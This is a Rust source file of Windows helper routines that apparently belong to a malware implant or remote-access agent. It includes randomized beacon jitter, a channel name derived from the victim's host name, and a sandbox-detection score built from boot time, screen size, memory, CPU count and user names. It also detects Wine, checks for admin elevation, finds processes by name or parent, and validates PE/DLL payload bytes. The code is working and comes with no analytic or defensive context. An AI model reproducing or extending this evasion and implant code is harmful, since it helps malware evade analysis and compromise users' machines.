//! Small shared helpers: clock, jitter, names, host facts, PE checks.
use crate::cmd;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{SystemTime, UNIX_EPOCH};

use windows::Win32::Foundation::{CloseHandle, FILETIME, HANDLE};
use windows::Win32::Security::{GetTokenInformation, TokenElevation, TOKEN_ELEVATION, TOKEN_QUERY};
use windows::Win32::System::SystemInformation::{
    GetSystemInfo, GetSystemTimeAsFileTime, GetTickCount64, GlobalMemoryStatusEx, MEMORYSTATUSEX,
    SYSTEM_INFO,
};
use windows::Win32::System::Threading::{GetCurrentProcess, GetProcessTimes, OpenProcessToken};
use windows::Win32::UI::WindowsAndMessaging::{GetSystemMetrics, SM_CXSCREEN, SM_CYSCREEN};

pub static DEBUG: AtomicBool = AtomicBool::new(false);

pub fn dbg(msg: &str) {
    if !DEBUG.load(Ordering::Relaxed) {
        return;
    }
    eprintln!("[{msg}]");
    use std::io::Write;
    let _ = std::fs::create_dir_all(crate::os::state::state_dir());
    if let Ok(mut f) = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(crate::os::state::state_dir().join("debug.log"))
    {
        let _ = writeln!(f, "{msg}");
    }
}

pub fn now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

/// Seconds since this process was created (not since install).
pub fn uptime() -> u64 {
    let ticks = |f: &FILETIME| ((f.dwHighDateTime as u64) << 32) | f.dwLowDateTime as u64;
    unsafe {
        let mut created = FILETIME::default();
        let (mut exit, mut kernel, mut user) = (
            FILETIME::default(),
            FILETIME::default(),
            FILETIME::default(),
        );
        if GetProcessTimes(
            GetCurrentProcess(),
            &mut created,
            &mut exit,
            &mut kernel,
            &mut user,
        )
        .is_err()
        {
            return 0;
        }
        let wall = GetSystemTimeAsFileTime();
        ticks(&wall).saturating_sub(ticks(&created)) / 10_000_000
    }
}

pub fn rand_u32() -> u32 {
    let mut b = [0u8; 4];
    unsafe {
        let _ = windows::Win32::Security::Cryptography::BCryptGenRandom(
            None,
            &mut b,
            windows::Win32::Security::Cryptography::BCRYPT_USE_SYSTEM_PREFERRED_RNG,
        );
    }
    u32::from_le_bytes(b)
}

pub fn jitter(base: u64) -> u64 {
    base * (70 + (rand_u32() % 61)) as u64 / 100
}

pub fn sanitize(s: &str) -> String {
    let mut o = String::new();
    for c in s.chars() {
        let c = c.to_ascii_lowercase();
        if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
            o.push(c);
        } else if !o.ends_with('-') {
            o.push('-');
        }
        if o.len() >= 90 {
            break;
        }
    }
    o.trim_matches('-').to_string()
}

pub fn host_name() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "win".into())
}

pub fn chan_name() -> String {
    sanitize(&format!("{}-{:03x}", host_name(), rand_u32() & 0xfff))
}
pub fn sandbox_score() -> u32 {
    let mut score = 0;
    unsafe {
        if GetTickCount64() < 10 * 60 * 1000 {
            score += 1; // recently booted
        }
        if GetSystemMetrics(SM_CXSCREEN) < 1024 || GetSystemMetrics(SM_CYSCREEN) < 720 {
            score += 1; // headless / tiny desktop
        }
        let mut m = MEMORYSTATUSEX {
            dwLength: std::mem::size_of::<MEMORYSTATUSEX>() as u32,
            ..Default::default()
        };
        if GlobalMemoryStatusEx(&mut m).is_ok() && m.ullTotalPhys < 3 * 1024 * 1024 * 1024 {
            score += 1; // small VM
        }
        let mut si = SYSTEM_INFO::default();
        GetSystemInfo(&mut si);
        if si.dwNumberOfProcessors < 2 {
            score += 1;
        }
    }
    let user = cmd::user_name().to_ascii_lowercase();
    if user.contains("sandbox") || user.contains("wdag") || user == "user" {
        score += 1;
    }
    score
}

pub fn is_elevated() -> bool {
    unsafe {
        let mut tok = HANDLE::default();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut tok).is_err() {
            return false;
        }
        let mut e = TOKEN_ELEVATION::default();
        let mut n = 0u32;
        let ok = GetTokenInformation(
            tok,
            TokenElevation,
            Some(&mut e as *mut _ as *mut core::ffi::c_void),
            std::mem::size_of::<TOKEN_ELEVATION>() as u32,
            &mut n,
        )
        .is_ok();
        let _ = CloseHandle(tok);
        ok && e.TokenIsElevated != 0
    }
}

/// PID by image name, or parent PID of a given PID.
pub fn pid_of_name(name: Option<&str>, parent_of: Option<u32>) -> Option<u32> {
    unsafe {
        let snap = windows::Win32::System::Diagnostics::ToolHelp::CreateToolhelp32Snapshot(
            windows::Win32::System::Diagnostics::ToolHelp::TH32CS_SNAPPROCESS,
            0,
        )
        .ok()?;
        let mut pe = windows::Win32::System::Diagnostics::ToolHelp::PROCESSENTRY32W {
            dwSize: std::mem::size_of::<
                windows::Win32::System::Diagnostics::ToolHelp::PROCESSENTRY32W,
            >() as u32,
            ..Default::default()
        };
        let mut out = None;
        if windows::Win32::System::Diagnostics::ToolHelp::Process32FirstW(snap, &mut pe).is_ok() {
            loop {
                let end = pe.szExeFile.iter().position(|&c| c == 0).unwrap_or(0);
                let img = String::from_utf16_lossy(&pe.szExeFile[..end]);
                if let Some(want) = name {
                    if img.eq_ignore_ascii_case(want) {
                        out = Some(pe.th32ProcessID);
                        break;
                    }
                }
                if let Some(me) = parent_of {
                    if pe.th32ProcessID == me {
                        out = Some(pe.th32ParentProcessID);
                        break;
                    }
                }
                if windows::Win32::System::Diagnostics::ToolHelp::Process32NextW(snap, &mut pe)
                    .is_err()
                {
                    break;
                }
            }
        }
        let _ = CloseHandle(snap);
        out
    }
}

/// True under Wine (HKLM\Software\Wine exists).
pub fn on_wine() -> bool {
    unsafe {
        let sub = crate::net::http::wide("Software\\Wine");
        let mut key = windows::Win32::System::Registry::HKEY::default();
        windows::Win32::System::Registry::RegOpenKeyExW(
            windows::Win32::System::Registry::HKEY_LOCAL_MACHINE,
            windows::core::PCWSTR(sub.as_ptr()),
            0,
            windows::Win32::System::Registry::KEY_READ,
            &mut key,
        )
        .is_ok()
    }
}
pub fn local_hour() -> u32 {
    // GetLocalTime is DST-aware
    unsafe { windows::Win32::System::SystemInformation::GetLocalTime().wHour as u32 }
}

pub fn hhmm() -> String {
    let t = unsafe { windows::Win32::System::SystemInformation::GetLocalTime() };
    format!("{:02}:{:02}", t.wHour, t.wMinute)
}

pub fn wake_at(hour: u32) -> u64 {
    let hour = hour as u64;
    let day = 86400;
    let local = now() + local_offset();
    let next = (local / day) * day + hour * 3600;
    let next = if next <= local { next + day } else { next };
    next - local_offset()
}

pub fn local_offset() -> u64 {
    // seconds east of UTC, derived from local vs system time
    unsafe {
        let l = windows::Win32::System::SystemInformation::GetLocalTime();
        let s = windows::Win32::System::SystemInformation::GetSystemTime();
        let lm = |t: &windows::Win32::Foundation::SYSTEMTIME| {
            ((t.wHour as u64) * 60 + t.wMinute as u64) * 60 + t.wSecond as u64
        };
        let diff = lm(&l) as i64 - lm(&s) as i64;
        let diff = if diff < -43200 {
            diff + 86400
        } else if diff > 43200 {
            diff - 86400
        } else {
            diff
        };
        diff.max(0) as u64
    }
}
pub fn chunk(s: &str, n: usize) -> Vec<String> {
    let mut v = Vec::new();
    let mut cur = String::new();
    for c in s.chars() {
        if cur.len() + c.len_utf8() > n {
            v.push(std::mem::take(&mut cur));
        }
        cur.push(c);
    }
    if !cur.is_empty() {
        v.push(cur);
    }
    v
}

pub fn valid_pe(b: &[u8]) -> bool {
    if b.len() < 0x100 || &b[0..2] != b"MZ" {
        return false;
    }
    let e = u32::from_le_bytes([b[0x3c], b[0x3d], b[0x3e], b[0x3f]]) as usize;
    if e + 6 > b.len() || &b[e..e + 4] != b"PE\0\0" {
        return false;
    }
    u16::from_le_bytes([b[e + 4], b[e + 5]]) == 0x8664
}

pub fn pe_is_dll(b: &[u8]) -> bool {
    let e = u32::from_le_bytes([b[0x3c], b[0x3d], b[0x3e], b[0x3f]]) as usize;
    if e + 24 > b.len() {
        return false;
    }
    u16::from_le_bytes([b[e + 22], b[e + 23]]) & 0x2000 != 0
}

pub fn is_hex64(s: &str) -> bool {
    s.len() == 64 && s.chars().all(|c| c.is_ascii_hexdigit())
}
